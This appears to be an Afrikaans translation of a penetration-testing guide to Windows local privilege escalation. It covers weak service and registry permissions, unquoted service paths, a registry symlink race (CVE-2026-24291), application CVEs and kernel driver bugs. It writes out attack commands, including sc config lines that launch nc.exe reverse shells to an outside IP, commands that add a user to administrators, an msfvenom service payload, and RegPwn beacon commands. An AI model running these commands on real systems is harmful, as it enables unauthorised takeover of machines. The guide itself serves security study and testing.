Get-Service
```

### <span class="translation-source-anchor" id="permissions"></span>Toestemmings

Jy kan **sc** gebruik om inligting oor ’n diens te kry

```bash
sc qc <service_name>
```

Dit word aanbeveel om die _Sysinternals_ -binêre lêer **accesschk** te gebruik om die vereiste voorregvlak vir elke diens na te gaan.

```bash
accesschk.exe -ucqv <Service_Name> #Check rights for different groups
```

Dit word aanbeveel om na te gaan of “Authenticated Users” enige diens kan wysig:

```bash
accesschk.exe -uwcqv "Authenticated Users" * /accepteula
accesschk.exe -uwcqv %USERNAME% * /accepteula
accesschk.exe -uwcqv "BUILTIN\Users" * /accepteula 2>nul
accesschk.exe -uwcqv "Todos" * /accepteula ::Spanish version
```

[Jy kan accesschk.exe vir XP hier aflaai](https://github.com/ankh2054/windows-pentest/raw/master/Privelege/accesschk-2003-xp.exe)

### <span class="translation-source-anchor" id="enable-service"></span>Aktiveer diens

As jy hierdie fout kry (byvoorbeeld met SSDPSRV):

_Stelselfout 1058 het voorgekom._\
_Die diens kan nie begin word nie, óf omdat dit gedeaktiveer is óf omdat geen geaktiveerde toestelle daarmee geassosieer is nie._

Jy kan dit aktiveer met

```bash
sc config SSDPSRV start= demand
sc config SSDPSRV obj= ".\LocalSystem" password= ""
```

**Neem in ag dat die diens upnphost afhanklik is van SSDPSRV om te werk (vir XP SP1)**

**’n Ander oplossing** vir hierdie probleem is om die volgende uit te voer:

```
sc.exe config usosvc start= auto
```

### <span class="translation-source-anchor" id="modify-service-binary-path"></span>**Wysig die diens se binêre pad**

In die scenario waar die groep “Authenticated users” **SERVICE_ALL_ACCESS** op ’n diens het, is dit moontlik om die diens se uitvoerbare binêre lêer te wysig. Om **sc** te wysig en uit te voer:

```bash
sc config <Service_Name> binpath= "C:\nc.exe -nv 127.0.0.1 9988 -e C:\WINDOWS\System32\cmd.exe"
sc config <Service_Name> binpath= "net localgroup administrators username /add"
sc config <Service_Name> binpath= "cmd \c C:\Users\nc.exe 10.10.10.10 4444 -e cmd.exe"

sc config SSDPSRV binpath= "C:\Documents and Settings\PEPE\meter443.exe"
```

### <span class="translation-source-anchor" id="restart-service"></span>Herbegin diens

```bash
wmic service NAMEOFSERVICE call startservice
net stop [service name] && net start [service name]
```

Voorregte kan deur verskeie toestemmings geëskaleer word:

- **SERVICE_CHANGE_CONFIG**: Laat die diens se binêre lêer herkonfigureer.
- **WRITE_DAC**: Maak dit moontlik om toestemmings te herkonfigureer, wat die vermoë meebring om dienskonfigurasies te verander.
- **WRITE_OWNER**: Laat eienaarskap verkry en toestemmings herkonfigureer.
- **GENERIC_WRITE**: Erwe die vermoë om dienskonfigurasies te verander.
- **GENERIC_ALL**: Erwe ook die vermoë om dienskonfigurasies te verander.

Vir die opsporing en uitbuiting van hierdie kwesbaarheid kan _exploit/windows/local/service_permissions_ gebruik word.

### <span class="translation-source-anchor" id="services-binaries-weak-permissions"></span>Swak toestemmings op diensbinêre lêers

As ’n diens as **`LocalSystem`**, **`LocalService`**, **`NetworkService`** of ’n bevoorregte domeinrekening loop, maar **gebruikers met lae voorregte die diens se EXE-lêer of sy ouergids kan wysig**, kan die diens dikwels gekaap word deur **die binêre lêer te vervang en die diens te herbegin**.

**Kyk of jy die binêre lêer wat deur ’n diens uitgevoer word, kan wysig** of of jy **skryftoestemmings op die vouer het** waar die binêre lêer geleë is ([**DLL-kaping**](dll-hijacking/index.html)).\
Jy kan elke binêre lêer wat deur ’n diens uitgevoer word met **wmic** (nie in system32 nie) opspoor en jou toestemmings met **icacls** nagaan:

```bash
for /f "tokens=2 delims='='" %a in ('wmic service list full^|find /i "pathname"^|find /i /v "system32"') do @echo %a >> %temp%\perm.txt

for /f eol^=^"^ delims^=^" %a in (%temp%\perm.txt) do cmd.exe /c icacls "%a" 2>nul | findstr "(M) (F) :\"
```

Jy kan ook **sc** en **icacls** gebruik:

```bash
sc qc <service_name>
icacls "C:\path\to\service.exe"

sc query state= all | findstr "SERVICE_NAME:" >> C:\Temp\Servicenames.txt
FOR /F "tokens=2 delims= " %i in (C:\Temp\Servicenames.txt) DO @echo %i >> C:\Temp\services.txt
FOR /F %i in (C:\Temp\services.txt) DO @sc qc %i | findstr "BINARY_PATH_NAME" >> C:\Temp\path.txt
```

Soek na gevaarlike ACL’s wat aan **`Everyone`**, **`BUILTIN\Users`** of **`Authenticated Users`** toegeken is, veral **`(F)`**, **`(M)`**, of **`(W)`** op die diens se uitvoerbare lêer of die gids waarin dit geleë is. ’n Praktiese misbruikproses is:<sup>[[27]](#references)</sup>

1. Bevestig die diensrekening en die pad na die uitvoerbare lêer met `sc qc <service_name>`.
2. Bevestig met `icacls <path>` dat die binêre lêer skryfbaar is.
3. Vervang die diens se binêre lêer met ’n loonvrag of ’n geldige kwaadwillige diensbinêre lêer.
4. Herbegin die diens met `sc stop <service_name> && sc start <service_name>` (of wag vir ’n herlaai / dienssneller).

Nuttige outomatiese kontroles:<sup>[[28]](#references)</sup>

```powershell
. .\PowerUp.ps1
Get-ModifiableServiceFile -Verbose

SharpUp.exe audit ModifiableServiceBinaries
. .\PrivescCheck.ps1
Invoke-PrivescCheck -Extended -Audit
```

> As ’n gewone gebruiker nie die diens kan herbegin nie, kyk of dit outomaties tydens die opstart begin, ’n mislukkingsaksie het wat dit weer begin, of indirek geaktiveer kan word deur die toepassing wat dit gebruik.

’n Skryfbare diens-EXE kan steeds deur die lopende proses gesluit wees. As ’n **.NET Framework-diens** ’n skryfbare aangrensende `<service>.exe.config` het, kan ’n misvormde konfigurasie veroorsaak dat die CLR tydens die volgende herbegin misluk, waardeur die EXE vrygestel word voordat `Main()` loop. Sodra die proses beëindig, kan die binêre lêer vervang word; uitvoering hang steeds van ’n daaropvolgende diensbegin af. Dit is ’n alternatief vir [AppDomainManager-konfigurasiekaping](dll-hijacking/index.html), wat die skryfbare konfigurasie gebruik sonder om die EXE te vervang. Binêre vervanging vereis ook skryftoegang tot die EXE, en ’n bestuurde vervanging benodig ’n geldige konfigurasie om te begin.<sup>[[45]](#references)</sup>

### <span class="translation-source-anchor" id="services-registry-modify-permissions"></span>Wysigtoestemmings vir diensregisterinskrywings

Jy moet nagaan of jy enige diensregisterinskrywing kan wysig.\
Jy kan jou **toestemmings** op ’n diens se **registerinskrywing** **nagaan** deur die volgende te doen:

```bash
reg query hklm\System\CurrentControlSet\Services /s /v imagepath #Get the binary paths of the services

#Try to write every service with its current content (to check if you have write permissions)
for /f %a in ('reg query hklm\system\currentcontrolset\services') do del %temp%\reg.hiv 2>nul & reg save %a %temp%\reg.hiv 2>nul && reg restore %a %temp%\reg.hiv 2>nul && echo You can modify %a

get-acl HKLM:\System\CurrentControlSet\services\* | Format-List * | findstr /i "<Username> Users Path Everyone"
```

Die oorspronklike toestemmingskontrole is soos volg geformuleer:

Daar moet nagegaan word of **Authenticated Users** of **NT AUTHORITY\INTERACTIVE** `FullControl`-toestemmings het. Indien wel, kan die binêre lêer wat deur die diens uitgevoer word, gewysig word.

Gaan na of **Authenticated Users** of **NT AUTHORITY\INTERACTIVE** skryftoestemmings vir die register op ’n bepaalde dienssleutel het. ’n ACL-inskrywing alleen bewys nie effektiewe toegang nie: weieringsinskrywings, die huidige token en oorgeërfde toestemmings is van belang. Register-sleutelregte staan los van die diensobjek se `SERVICE_CHANGE_CONFIG`- en `SERVICE_START`-regte. Vir eskalasie is ook ’n bruikbare dienskonfigurasieveld, ’n manier om die diens te aktiveer en ’n diensidentiteit met hoër voorregte nodig. Sien Microsoft se [register-sleutelregte](https://learn.microsoft.com/en-us/windows/win32/sysinfo/registry-key-security-and-access-rights) en [verwysing na diens-toegangsregte](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights).

Om die pad van die uitgevoerde binêre lêer te verander:

```bash
reg add HKLM\SYSTEM\CurrentControlSet\services\<service_name> /v ImagePath /t REG_EXPAND_SZ /d C:\path\new\binary /f
```

### <span class="translation-source-anchor" id="registry-symlink-race-to-arbitrary-hklm-value-write-atconfig"></span>Register-simbollinkrenloop na ’n arbitrêre HKLM-waardeskrywing (ATConfig)

Sommige Windows-toeganklikheidskenmerke skep per-gebruiker **ATConfig** -sleutels wat later deur ’n **SYSTEM** -proses na ’n HKLM-sessiesleutel gekopieer word. ’n **Renloop met ’n registersimbollink** kan daardie skryfbewerking met verhoogde voorregte na **enige HKLM-pad** herlei, wat ’n primitief vir **waardeskrywing** na ’n arbitrêre HKLM-pad bied.<sup>[[18]](#references)</sup>

Sleutelliggings (voorbeeld: skermsleutelbord `osk`):

- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\ATs` lys geïnstalleerde toeganklikheidskenmerke.
- `HKCU\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\ATConfig\<feature>` stoor gebruikerbeheerde konfigurasie.
- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\Session<session id>\ATConfig\<feature>` word tydens aanmelding/veilige-werkskerm-oorgange geskep en is deur die gebruiker skryfbaar.

Misbruikvloei (CVE-2026-24291 / ATConfig):

1. Vul die **HKCU ATConfig** -waarde in wat jy wil hê SYSTEM moet skryf.
2. Aktiveer die kopie na die veilige werkskerm (bv. **LockWorkstation**), wat die AT-makelaarvloei begin.
3. **Wen die renloop** deur ’n **oplock** op `C:\Program Files\Common Files\microsoft shared\ink\fsdefinitions\oskmenu.xml` te plaas; wanneer die oplock afgaan, vervang die **HKLM Session ATConfig** -sleutel met ’n **registerskakel** na ’n beskermde HKLM-teiken.
4. SYSTEM skryf die aanvallergekose waarde na die herlei HKLM-pad.

Sodra jy ’n arbitrêre HKLM-waardeskrywing kan doen, beweeg oor na LPE deur dienskonfigurasiewaardes te oorskryf:

- `HKLM\SYSTEM\CurrentControlSet\Services\<svc>\ImagePath` (EXE/opdragreël)
- `HKLM\SYSTEM\CurrentControlSet\Services\<svc>\Parameters\ServiceDll` (DLL)

Kies ’n diens wat ’n gewone gebruiker kan begin (bv. **`msiserver`**) en aktiveer dit ná die skryfbewerking. **Let wel:** die openbare ontginningsimplementering **sluit die werkstasie** as deel van die renloop.

Voorbeeldnutsgoed (RegPwn BOF / selfstandig):<sup>[[19]](#references)</sup>

```bash
beacon> regpwn C:\payload.exe SYSTEM\CurrentControlSet\Services\msiserver ImagePath
beacon> regpwn C:\evil.dll SYSTEM\CurrentControlSet\Services\SomeService\Parameters ServiceDll
net start msiserver
```

### <span class="translation-source-anchor" id="services-registry-appenddataaddsubdirectory-permissions"></span>AppendData-/AddSubdirectory-toestemmings vir die Dienste-register

As jy hierdie toestemming oor ’n register het, beteken dit dat **jy subregisters daaruit kan skep**. In die geval van Windows-dienste is dit **genoeg om arbitrêre kode uit te voer:**


{{#ref}}
appenddata-addsubdirectory-permission-over-service-registry.md
{{#endref}}

### <span class="translation-source-anchor" id="unquoted-service-paths"></span>Ongekwoteerde dienspaadjies

As die pad na ’n uitvoerbare lêer nie tussen aanhalingstekens staan nie, sal Windows probeer om elke voorvoegsel vóór ’n spasie uit te voer.

Byvoorbeeld, vir die pad `C:\Program Files\Some Folder\Service.exe` sal Windows probeer om die volgende uit te voer:

```bash
C:\Program.exe
C:\Program Files\Some.exe
C:\Program Files\Some Folder\Service.exe
```

Lys alle ongekwoteerde dienspaadjies, met uitsluiting van dié wat aan ingeboude Windows-dienste behoort:

```bash
wmic service get name,pathname,displayname,startmode | findstr /i auto | findstr /i /v "C:\Windows" | findstr /i /v '\"'
wmic service get name,displayname,pathname,startmode | findstr /i /v "C:\Windows\system32" | findstr /i /v '\"'  # Not only auto services

# Using PowerUp.ps1
Get-ServiceUnquoted -Verbose
```

```bash
for /f "tokens=2" %%n in ('sc query state^= all^| findstr SERVICE_NAME') do (
	for /f "delims=: tokens=1*" %%r in ('sc qc "%%~n" ^| findstr BINARY_PATH_NAME ^| findstr /i /v /l /c:"c:\windows\system32" ^| findstr /v /c:"\""') do (
		echo %%~s | findstr /r /c:"[a-Z][ ][a-Z]" >nul 2>&1 && (echo %%n && echo %%~s && icacls %%s | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%") && echo.
	)
)
```

```bash
gwmi -class Win32_Service -Property Name, DisplayName, PathName, StartMode | Where {$_.StartMode -eq "Auto" -and $_.PathName -notlike "C:\Windows*" -and $_.PathName -notlike '"*'} | select PathName,DisplayName,Name
```

**Jy kan hierdie kwesbaarheid opspoor en uitbuit** met metasploit: `exploit/windows/local/trusted\_service\_path` Jy kan met metasploit handmatig ’n diensbinêre lêer skep:

```bash
msfvenom -p windows/exec CMD="net localgroup administrators username /add" -f exe-service -o service.exe
```

### <span class="translation-source-anchor" id="recovery-actions"></span>Herstelaksies

Windows laat gebruikers toe om aksies te spesifiseer wat uitgevoer moet word as ’n diens faal. Hierdie funksie kan so opgestel word dat dit na ’n binêre lêer verwys. As hierdie binêre lêer vervang kan word, kan voorregte-eskalasie moontlik wees. Meer besonderhede is beskikbaar in die [amptelike dokumentasie](<https://docs.microsoft.com/en-us/previous-versions/windows/it-pro/windows-server-2008-R2-and-2008/cc753662(v=ws.11)?redirectedfrom=MSDN>).

## <span class="translation-source-anchor" id="scheduled-task-script-targets"></span>Teikens van geskeduleerde taakskrifte

Vir ’n geaktiveerde taak wat `cmd.exe /c` met ’n `.bat`- of `.cmd`-lêer uitvoer, gaan die skrif na wat in die **aksieargumente** genoem word, sowel as `cmd.exe`. Dieselfde geld vir ’n interpreter se eksplisiete lêerargument, soos PowerShell `-File`. As ’n geskeduleerde bondellêer ’n letterlike PowerShell `-File`-aanroep bevat, ondersoek ook die ACL van die genoemde skrif; veranderlikes, voorwaardes en dopskakeling moet handmatig opgespoor word. ’n Skrif of ouergids waarop die oproeper kan skryf, is slegs ’n leidraad vir uitvoering oor rekeninggrense heen wanneer die opgestelde taakhoof van die oproeper verskil en die taak daardie aksie werklik bereik. ’n ACL wat slegs byvoeging toelaat, kan vir skrifte belangrik wees, maar ’n vroeëre `exit` of ander beheer-vloei kan veroorsaak dat bygevoegde reëls nooit bereik word nie. Bevestig die effektiewe ACL’s, [taakuitvoeringskonteks](https://learn.microsoft.com/en-us/windows/win32/taskschd/security-contexts-for-running-tasks), werkgids, sneller en toepassingsbeheerbeleid voordat jy aanspraak maak op eskalasie. Inventarisering moet nie die skrif wysig of die taak begin nie.

## <span class="translation-source-anchor" id="named-streams-on-accessible-files"></span>Benoemde strome op toeganklike lêers

Op NTFS kan ’n leesbare lêer ’n benoemde `:$DATA`-stroom hê waarvan die inhoud nie in ’n gewone gidslys vertoon word nie. Vir ’n klein, relevante stel toeganklike rugsteun- of konfigurasielêers, gaan die stroom se **name en groottes** na voordat jy enige inhoud oopmaak; Windows maak dit beskikbaar deur [`FindFirstStreamW` / `FindNextStreamW`](https://learn.microsoft.com/en-us/windows/win32/fileio/file-streams), en PowerShell se [`Get-Item -Stream *`](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.management/get-item). ’n Stroomnaam wat op ’n geheim dui, is slegs ’n leidraad. Gaan die lêer se effektiewe leestoegang, die lêerstelsel se ondersteuning vir strome, of die stroom bruikbare aanmeldbesonderhede bevat, en by watter rekening dit werklik aanmeld, na. Vermy rekursiewe stroomskanderings en die vertoon van stroominhoud tydens roetine-inventarisering.

## <span class="translation-source-anchor" id="scheduled-windows-driver-kit-helper-inputs"></span>Geskeduleerde Windows Driver Kit-helperinsette

Die opsionele Windows Driver Kit bevat `StandaloneRunner.exe`, wat `command.txt`, `reboot.rsf` en ’n projeklêer `working\rsf.rsf` uit sy loopgids kan gebruik. ’n Geskeduleerde taak of diens wat hierdie helper met ’n bevoorregte rekening begin, kan laevoorreg-skryftoegang tot daardie invoere omskep in kode-uitvoering binne daardie rekening se konteks, selfs wanneer die helper-uitvoerbare lêer self beskerm is. Bevestig die bevoorregte verbruiker en dat **albei** meegaande lêers geskep of gewysig kan word; om net die helper te vind, is onvoldoende.

Vir ’n geskeduleerde taak, ondersoek die aksie se [`WorkingDirectory`](https://learn.microsoft.com/en-us/windows/win32/taskschd/execaction-workingdirectory) en die ACL’s van die twee meegaande lêerpaaie. As die taak nie ’n werkgids spesifiseer nie, is die uitvoerbare lêer se gids slegs ’n leidraad om te verifieer, nie bewys van waar die taak sy invoere lees nie. Daar moet ook aan die voorvereiste vir die projek se werklêer voldoen word. Gaan die werklike taakhoof na eerder as om aan te neem dat dit as SYSTEM loop.

## <span class="translation-source-anchor" id="applications"></span>Toepassings

### <span class="translation-source-anchor" id="installed-applications"></span>Geïnstalleerde toepassings

Gaan die **toestemmings van die binêre lêers** na (dalk kan jy een oorskryf en voorregte verhoog) en dié van die **vouers** ([DLL-kaping](dll-hijacking/index.html)).

```bash
dir /a "C:\Program Files"
dir /a "C:\Program Files (x86)"
reg query HKEY_LOCAL_MACHINE\SOFTWARE

Get-ChildItem 'C:\Program Files', 'C:\Program Files (x86)' | ft Parent,Name,LastWriteTime
Get-ChildItem -path Registry::HKEY_LOCAL_MACHINE\SOFTWARE | ft Name
```

#### <span class="translation-source-anchor" id="checkmk-windows-agent-repair-path"></span>Herstelpad vir Checkmk Windows-agent

[CVE-2024-0670](https://checkmk.com/werk/16361) raak ouer Checkmk Windows-agente wat opdraglêers in `C:\Windows\Temp` geskryf het en daarna ’n reeds bestaande skryfbeskermde lêer uitgevoer het wanneer vervanging misluk het. Die verskaffer het die probleem reggestel in 2.1.0p40, 2.2.0p23, 2.3.0b1 en 2.4.0b1. Gaan die volledige geïnstalleerde pleistervlak na en of die betrokke agentbewerking kan loop; ’n etiket wat slegs die tak aandui, soos `2.1`, kan nie blootstelling bevestig nie. Inventarisering kan die weergawe, diensstatus en Temp-toestemmings nagaan sonder om lêers te skep of agentopdragte te aktiveer.

#### <span class="translation-source-anchor" id="adselfservice-plus-saml-service-review"></span>Hersiening van die ADSelfService Plus SAML-diens

[CVE-2022-47966](https://www.manageengine.com/security/advisory/CVE/cve-2022-47966.html) het ADSelfService Plus-bouweergawe 6210 en vroeër geraak; die verskaffer het dit in bouweergawe 6211 reggestel. Dit is slegs relevant as SAML SSO **geaktiveer is of was** . ’n Geïnstalleerde produkinskrywing of dienspad is dus ’n leidraad, nie ’n kwesbaarheidsbevinding nie: bevestig die presiese bouweergawe, die geskiedenis van die SAML-konfigurasie, die diens se netwerkbereikbaarheid en die rekening waaronder dit loop. Kode-uitvoering deur die diens erf daardie rekening se voorregte; uitvoering as SYSTEM vereis ’n instansie wat as SYSTEM loop. ’n Leesbare `OfflineBackup_*.ezip` in die produk se Backup-gids is ’n afsonderlike leidraad oor ’n geënkripteerde rugsteun, nie bewys van ’n bruikbare geloofsbrief of hierdie SAML-kwesbaarheid nie. Teken die pad en toegangsregte aan sonder om dit tydens roetine-inventarisering uit te pak.

#### <span class="translation-source-anchor" id="jenkins-controller-and-domain-account-boundaries"></span>Jenkins-beheerder- en domeinrekeninggrense

Onderskei op ’n Windows Jenkins-beheerder tussen toestemming om ’n taak te skep of op te stel en toestemming om dit te begin: [Jenkins dokumenteer dit as afsonderlike regte: `Job/Create`, `Job/Configure` en `Job/Build`](https://www.jenkins.io/doc/book/security/access-control/permissions/). ’n Ingestelde skedule of afstandsneller kan ’n ander bouroete bied, maar bevestig dat dit geaktiveer is en dat die bou werklik uitgevoer word. Uitvoering gebruik die identiteit van die beheerder of gekose agent, en ’n gestoorde aanmeldbewys is slegs bruikbaar as die taak toegang tot die omvang daarvan het. Ondersoek afsonderlik toegang tot `JENKINS_HOME`-metadata: Jenkins hou aanmeldbewysmateriaal en enkripsiesleutels in `credentials.xml`, `secrets/hudson.util.Secret` en `secrets/master.key` ([Jenkins se geheimeberging](https://www.jenkins.io/doc/developer/security/secrets/)). Die blote teenwoordigheid daarvan openbaar nie ’n wagwoord nie; verifieer **leestoegang tot die vereiste lêers** en ’n afsonderlike pad waar dieselfde rekening hergebruik word, sonder om geheime in gedeelde uitvoer te vertoon. As daardie rekening skryftoegang tot die AD-gebruikersobjek se `scriptPath` het, bevestig ’n skryfbare skrippad en ’n werklike aanmelding of geskeduleerde proses wat as die teikengebruiker loop voordat jy dit as uitvoering oor verskillende gebruikers heen beskou. Verdere groepbeheer vereis dat effektiewe AD-regte afsonderlik geverifieer word.

#### <span class="translation-source-anchor" id="azure-pipelines-self-hosted-agent-identity"></span>Identiteit van ’n Azure Pipelines-selfgehoste agent

Vir ’n Azure DevOps Server- of Azure Pipelines-projek, onderskei toestemming om ’n pyplyn **te skep of te wysig** van toestemming om dit **in die tou te plaas** en die gekose agentpoel te gebruik; [Microsoft dokumenteer pyplyntoestemmings](https://learn.microsoft.com/en-us/azure/devops/pipelines/policies/permissions?view=azure-devops) en [magtiging van poele](https://learn.microsoft.com/en-us/azure/devops/pipelines/agents/pools-queues?view=azure-devops) afsonderlik. As ’n rekening met laer voorregte ’n skriptstap kan indien en daardie pyplyn op ’n selfgehoste Windows-agent kan laat loop, word die stap uitgevoer as die [agent se gekonfigureerde bedryfstelselrekening](https://learn.microsoft.com/azure/devops/pipelines/agents/agents). Verifieer die presiese pyplyn, beperkings op takke/hulpbronne, gemagtigde poel, uitvoerbare taak en agentdiensidentiteit voordat jy ’n oorgang tussen gebruikers of na SYSTEM beweer. ’n Geïnstalleerde agent, projekrol of skryftoegang tot ’n bewaarplek is op sigself slegs ’n leidraad; gaan toestemmings en plaaslike diensmetadata na sonder om ’n bou tydens passiewe opsomming te begin.

#### <span class="translation-source-anchor" id="microsoft-entra-connect-sync-credentials"></span>Microsoft Entra Connect Sync-aanmeldbewyse

[Microsoft onderskei](https://learn.microsoft.com/en-us/entra/identity/hybrid/connect/reference-connect-accounts-permissions) die **ADSync-diensrekening**, wat die sinkroniseringsdiens laat loop en toegang tot sy SQL-databasis verkry, van die **AD DS-koppelaarrekening**, waarvan die gidstoestemmings afhang van die gekonfigureerde sinkroniseringskenmerke. Koppelaar-aanmeldbewyse word geënkripteer in daardie databasis gestoor, met sleutelmateriaal wat [deur DPAPI onder die ADSync-diensrekening beskerm word](https://learn.microsoft.com/en-us/entra/identity/hybrid/connect/concept-adsync-service-account). ’n Geïnstalleerde sinkroniseringsdiens, ’n groep met ’n naam wat na plaaslike administrateurregte klink, of blote sigbaarheid van die databasis bewys nie dat ’n aanmeldbewys ontsyferbaar is of dat daar domeinvoorregte-eskalasie moontlik is nie. Gaan die werklike databasistoegangsregte, toegang tot die diensrekening/sleutel, die installasie- en SQL-uitleg, die gekonfigureerde koppelaaridentiteit en daardie identiteit se effektiewe AD-voorregte afsonderlik na. Roetine-opsomming behoort slegs diens- en toegangsmetadata te toon, en nie die gestoorde geheime te navraag of vertoon nie.

#### <span class="translation-source-anchor" id="printer-driver-support-dll-permissions"></span>Toestemmings vir drukkerbestuurder-ondersteunings-DLL’s

’n Geïnstalleerde drukkerbestuurder kan ondersteunings-DLL’s onder `C:\ProgramData` stoor en dit in ’n drukproses met hoër voorregte laai. Gaan die presiese bestuurdergids en DLL-ACL’s na, insluitend ouergidse en herkoppelingspunte, selfs al word WMI-opsomming van drukkers geweier. Vir die [Ricoh-drukkerbestuurderkwessie CVE-2019-19363](https://www.ricoh.com/info/2020/0122_1) was die gerapporteerde pad `C:\ProgramData\RICOH_DRV\<driver>\_common\dlz`; [die oorspronklike bekendmaking](https://www.pentagrid.ch/de/blog/local-privilege-escalation-in-ricoh-printer-drivers-for-windows-cve-2019-19363/) beskryf hoe DLL’s deur `PrintIsolationHost.exe` gelaai word. ’n Skryfbare ACL is slegs ’n leidraad: verifieer effektiewe skryftoegang ná weieringsinskrywings, dat die betrokke drywer geïnstalleer is en die lêer onder ’n bevoorregte identiteit laai, en of die verskaffer se opgedateerde drywer of sekuriteitsprogram die installasieprobleem opgelos het. Moenie kwesbaarheid aflei slegs op grond van die gidsnaam of drywerweergawe nie.

### <span class="translation-source-anchor" id="write-permissions"></span>Skryftoestemmings

Kyk of jy ’n konfigurasielêer kan wysig om ’n spesiale lêer te lees, of of jy ’n binêre lêer kan wysig wat deur ’n Administrateur-rekening uitgevoer gaan word (schedtasks).

’n Manier om swak toestemmings vir vouers/lêers op die stelsel te vind, is om die volgende uit te voer:

```bash
accesschk.exe /accepteula
# Find all weak folder permissions per drive.
accesschk.exe -uwdqs Users c:\
accesschk.exe -uwdqs "Authenticated Users" c:\
accesschk.exe -uwdqs "Everyone" c:\
# Find all weak file permissions per drive.
accesschk.exe -uwqs Users c:\*.*
accesschk.exe -uwqs "Authenticated Users" c:\*.*
accesschk.exe -uwdqs "Everyone" c:\*.*
```

```bash
icacls "C:\Program Files\*" 2>nul | findstr "(F) (M) :\" | findstr ":\ everyone authenticated users todos %username%"
icacls ":\Program Files (x86)\*" 2>nul | findstr "(F) (M) C:\" | findstr ":\ everyone authenticated users todos %username%"
```

```bash
Get-ChildItem 'C:\Program Files\*','C:\Program Files (x86)\*' | % { try { Get-Acl $_ -EA SilentlyContinue | Where {($_.Access|select -ExpandProperty IdentityReference) -match 'Everyone'} } catch {}}

Get-ChildItem 'C:\Program Files\*','C:\Program Files (x86)\*' | % { try { Get-Acl $_ -EA SilentlyContinue | Where {($_.Access|select -ExpandProperty IdentityReference) -match 'BUILTIN\Users'} } catch {}}
```

### <span class="translation-source-anchor" id="notepad-plugin-autoload-persistenceexecution"></span>Notepad++-inprop se outolaai-volharding/uitvoering

Notepad++ laai enige inprop-DLL in sy `plugins`-subgidse outomaties. As ’n skryfbare draagbare/kopie-installasie beskikbaar is, veroorsaak die byvoeging van ’n kwaadwillige inprop outomatiese kode-uitvoering binne `notepad++.exe` by elke bekendstelling (ook vanaf `DllMain` en inprop-terugroepe).

{{#ref}}
notepad-plus-plus-plugin-autoload-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="run-at-startup"></span>Begin by opstart

**Kyk of jy ’n registerinskrywing of binêre lêer kan oorskryf wat deur ’n ander gebruiker uitgevoer gaan word.**\
**Lees** die **volgende bladsy** om meer te wete te kom oor interessante **outobegin-liggings om voorregte te verhoog**:


{{#ref}}
privilege-escalation-with-autorun-binaries.md
{{#endref}}

### <span class="translation-source-anchor" id="drivers"></span>Drywers

Vir primitiewe vir geheuekorrupsie in drywers en gebruike ná primitiewe, begin by die [Windows-kernelnavorsingsindeks](../../binary-exploitation/windows-kernel-exploitation/README.md). Rasse in lêerbewerkings en foute in toegangskontroles bly hieronder geskakel.

Soek na moontlike **vreemde/kwesbare derdeparty-** drywers

```bash
driverquery
driverquery.exe /fo table
driverquery /SI
```

As ’n drywer ’n primitief vir arbitrêre kernlees/-skryf blootstel (algemeen in swak ontwerpte IOCTL-hanteerders), kan jy voorregte verhoog deur ’n SYSTEM-token direk uit kerngeheue te steel.<sup>[[13]](#references)</sup> Sien die stap-vir-stap-tegniek hier:

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/arbitrary-kernel-rw-token-theft.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/windows-kernel-rootkits-and-dkom.md
{{#endref}}

{{#ref}}
kernel-mode-file-access-check-bypass.md
{{#endref}}

Verwante materiaal oor Windows-kernuitbuiting:

Vir ’n geval met ’n kernmodus-ringbuffer en lees-/skryfregisters wat deur die gebruiker geskryf kan word, sien die [USB MIDI-lusgestroomde variant](../../binary-exploitation/array-indexing.md#kernel-driver-variant-usb-midi-looped-streaming).

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/windows-kernel-type-confusion-to-npfs-arbitrary-rw.md
{{#endref}}

Vir wedlooptoestandfoute waar die kwesbare oproep ’n aanvallerbeheerde Object Manager-pad oopmaak, kan die doelbewuste vertraging van die opsoekproses (met komponente van maksimumlengte of diep gidskettings) die tydvenster van mikrosekondes tot tientalle mikrosekondes verleng:

{{#ref}}
kernel-race-condition-object-manager-slowdown.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/afd-rio-buffer-uaf.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/usb-midi-packet-size-pool-overflow.md
{{#endref}}

#### <span class="translation-source-anchor" id="cancel-safe-queue-uafs-paged-pool-disclosures-and-io-ring-pivots"></span>Gebruik-na-vrymaak-foute in kanselleerveilige rye, lekkasies uit gepagineerde poele en I/O-ringdraaipunte

Sommige Windows-kern-LPE-kettings kan uit twee afsonderlik swak foute saamgestel word: ’n **lewensduur-wedloop in ’n kanselleerveilige ry** wat ’n versoek/CBD bevry terwyl die ry-slot steeds gehou word, en ’n **lekkasie weens slotvrystelling voor kopiëring** wat ’n bevryde gepagineerde-poel-toewysing tydens `RtlCopyToUser` uitlek.<sup>[[29]](#references)</sup>

Oudit- en uitbuitingsaantekeninge:

- **Bevry onder slot + kanselleer daarna**: soek na ’n suksesroete wat **Verkry -> CompleteRequest/bevry -> Vrystel** uitvoer, terwyl die kanselleringsroete **Verkry -> RemoveIo(verouderde wyser) -> Vrystel -> CompleteCanceledIo** uitvoer. As die suksesroete `FltCompletePendedPreOperation` / `FltpFreeIrpCtrl` bereik voordat die CBDQ/CSQ-slot vrygestel word, kan ’n draad wat in `NtCancelIoFileEx -> IopCsqCancelRoutine` geblokkeer is later hervat en ’n bevryde `PFLT_CALLBACK_DATA` aan die drywer se verwyderterugroep deurgee.
- **Hergebruik die bevryde ryobjek** met ’n aanvallerbeheerde toewysing uit die gepagineerde poel van dieselfde grootte. `NPFS`-data-ryinskrywings is nuttig omdat die loonvrag en grootte beheerbaar is, en jy hulle later met pyp-lees-/loerbewerkings kan ondersoek. As die bevryde objek skakels na ’n lys bevat, oorskryf hulle met ’n **sikliese lys van vals versoeknodusse in gebruikersgeheue** , sodat die drywer herhaaldelik aanvallerbepaalde versoekstrukture verwerk in plaas daarvan om by die oorspronklike lystoekop te stop.
